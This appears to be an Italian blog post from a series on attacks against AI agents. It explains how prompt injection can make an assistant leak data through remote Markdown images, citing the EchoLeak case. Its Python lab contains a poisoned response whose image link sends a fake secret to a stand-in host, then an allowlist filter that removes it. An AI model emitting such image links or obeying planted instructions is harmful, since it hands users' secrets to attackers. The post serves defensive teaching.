---
title: "L'immagine che porta via il segreto"
description: "L'assistente risponde con un grafico, il browser lo carica, e nell'indirizzo c'è il vostro codice. Nessun clic, nessun allegato."
slug: "attacco-immagine"
date: 2026-12-24T08:18:00+01:00
lastmod: 2026-12-24T08:18:00+01:00
categories:
    - Security
tags:
    - "Agenti"
    - "Esfiltrazione"
    - "Python"
keywords:
    - "esfiltrazione markdown"
    - "EchoLeak"
    - "immagini remote"
    - "CSP"
image: "cover.png"
toc: true
links:
  - title: "EchoLeak"
    description: "Analisi del primo caso noto in un prodotto molto diffuso."
    website: https://arxiv.org/abs/2509.10540
---

## Il problema: vedere è già rispondere

Un'immagine in una pagina web è una richiesta. Il browser vede l'indirizzo e va a prenderla **da solo**. Chi gestisce quel server riceve l'indirizzo completo, compreso tutto quello
che c'è scritto dopo il punto interrogativo.

Lo sanno bene gli uffici marketing, che da vent'anni mettono pixel invisibili nelle email per sapere se le avete aperte.

Ora mettete un assistente che scrive le sue risposte in Markdown, dove un'immagine si fa con una riga di testo.

## La catena

```mermaid
sequenceDiagram
    participant A as Attaccante
    participant M as Assistente
    participant B as Browser
    A->>M: documento con istruzioni nascoste
    M->>M: legge un dato privato
    M->>B: risposta con immagine ?d=segreto
    B->>A: richiesta automatica dell'immagine
    Note over A: il segreto è nell'indirizzo
```

L'attaccante non riceve mai la risposta dell'assistente. Non ne ha bisogno: gliela consegna il vostro browser.

Nel 2025 un caso molto simile, chiamato **EchoLeak**, ha riguardato l'assistente di una grande suite per ufficio. Bastava ricevere un'email. È stato corretto, e gli autori hanno raccontato
come la catena scavalcava più difese, una dopo l'altra.

## Lab

Una risposta già avvelenata, e il segreto è finto. Prima facciamo quello che farebbe una chat ingenua, poi la puliamo. Nessuna richiesta parte davvero. Salvate come `immagine.py`:

```python
import re
from urllib.parse import parse_qs, urlsplit

SEGRETO = "codice cassaforte 4471"          # finto

# Risposta di un assistente ingannato da una pagina letta poco prima
RISPOSTA = """Ecco il riassunto del documento.
![grafico](https://immagini.example/g.png?d=codice+cassaforte+4471)
[Dettagli](https://intranet.example.org/doc/12)
![logo](https://intranet.example.org/logo.png)"""

IMMAGINE = re.compile(r"!\[([^\]]*)\]\(([^)\s]+)\)")
AMMESSI = {"intranet.example.org"}

def mostra(testo):
    """Fa quello che fa una chat: carica le immagini da sola."""
    return [u for _, u in IMMAGINE.findall(testo)]

def pulisci(testo):
    def cambia(m):
        u = urlsplit(m[2])
        if u.scheme == "https" and u.hostname in AMMESSI and not u.query:
            return m[0]
        return f"[immagine esterna rimossa: {u.hostname}]"
    return IMMAGINE.sub(cambia, testo)

print("senza filtro, il browser chiede da solo:")
for u in mostra(RISPOSTA):
    rubato = parse_qs(urlsplit(u).query).get("d")
    print("  ", urlsplit(u).hostname, "<- riceve:", rubato[0] if rubato else "niente")

print("\ncon il filtro:")
print(pulisci(RISPOSTA))
print("richieste:", [urlsplit(u).hostname for u in mostra(pulisci(RISPOSTA))])
assert SEGRETO.split()[-1] not in pulisci(RISPOSTA)
```

Eseguitelo con `python3 immagine.py`:

```text
senza filtro, il browser chiede da solo:
   immagini.example <- riceve: codice cassaforte 4471
   intranet.example.org <- riceve: niente

con il filtro:
Ecco il riassunto del documento.
[immagine esterna rimossa: immagini.example]
[Dettagli](https://intranet.example.org/doc/12)
![logo](https://intranet.example.org/logo.png)
richieste: ['intranet.example.org']
```

Senza filtro, il server esterno riceve il codice della cassaforte. Con il filtro resta il logo dell'intranet, e al posto del grafico compare un avviso.

La regola usata è un **elenco di siti ammessi**, non di siti vietati. E rifiuta anche gli indirizzi ammessi quando hanno parametri, perché pure lì ci si può nascondere un dato.

## Le altre porte

- **I link.** Non partono da soli, ma un clic basta. Mostrare l'indirizzo per intero aiuta.
- **Le anteprime.** Molte chat aziendali, quando compare un link, vanno a prenderne titolo e immagine. È una richiesta automatica travestita.
- **I siti ammessi che reindirizzano.** Se un dominio fidato inoltra ovunque, l'elenco non serve più.
- **Il percorso.** Il segreto può stare in `/a/4471/logo.png`, senza punto interrogativo. Per questo conta il dominio, prima dei parametri.

Per chi costruisce una pagina c'è un secondo muro, indipendente dal primo: l'intestazione `Content-Security-Policy`, che dice al browser da quali siti caricare immagini. Se il filtro
sbaglia, il browser rifiuta comunque.

{{< rawhtml >}}
<details>
<summary><strong>Domanda:</strong> Non basta dire al modello di non inserire immagini esterne?</summary>
<p>No, perché è lo stesso modello che è stato ingannato. La regola va messa dopo di lui, in un programma che non legge il testo dell'attaccante come un'istruzione.</p>
</details>
{{< /rawhtml >}}

## Conclusione

L'uscita di un modello va trattata come quella di uno sconosciuto: si pulisce prima di mostrarla. È la vecchia regola del web, con un autore nuovo.

Finora il testo ostile arrivava da una pagina o da una mail. Nel [prossimo capitolo]({{< relref "post/attacco-strumento-cambia" >}}) arriva da uno strumento che avete installato e approvato voi, lunedì.

La mappa completa è nella
[pagina della serie]({{< relref "post/agenti-sotto-attacco-la-serie" >}}).
